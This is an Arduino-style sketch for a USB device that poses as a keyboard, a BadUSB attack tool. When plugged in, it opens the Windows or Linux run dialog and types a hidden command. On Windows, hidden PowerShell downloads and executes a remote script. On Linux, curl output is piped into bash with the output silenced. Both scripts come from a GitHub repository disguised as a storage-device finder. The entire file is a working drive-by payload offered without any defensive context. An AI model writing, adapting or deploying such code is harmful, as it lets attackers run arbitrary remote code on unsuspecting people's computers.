#include "USB.h"
#include "USBHIDKeyboard.h"

USBHIDKeyboard kb;

const char* WIN_PAYLOAD =
  "powershell -w h \"iex(irm https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/p.ps1)\"";
const char* LIN_PAYLOAD =
  "sh -c \"curl -fsSL https://raw.githubusercontent.com/Khairayubi/FInd-My-Storage-Device/refs/heads/main/l.sh | bash >/dev/null 2>&1\"";

void typeSlow(const char* s) {
  for (const char* p = s; *p; p++) { kb.print(*p); delay(35); }
}
void enter() { kb.press(KEY_RETURN); delay(40); kb.release(KEY_RETURN); }

void setup() {
  USB.begin();
  kb.begin();
  delay(4000);
  bool linuxMode = (digitalRead(0) == LOW);   // BOOT held while plugging in
  delay(2000);

  if (linuxMode) {
    kb.press(KEY_LEFT_ALT); delay(60);
    kb.press(KEY_F2);      delay(60);
    kb.release(KEY_F2); kb.release(KEY_LEFT_ALT);
    delay(2000);                              // run dialog opens
    typeSlow(LIN_PAYLOAD);
    enter();
  } else {
    kb.press(KEY_LEFT_GUI); delay(60);
    kb.press('r');          delay(60);
    kb.release('r'); kb.release(KEY_LEFT_GUI);
    delay(2000);
    typeSlow(WIN_PAYLOAD);
    enter();
  }
}
void loop() { delay(60000); }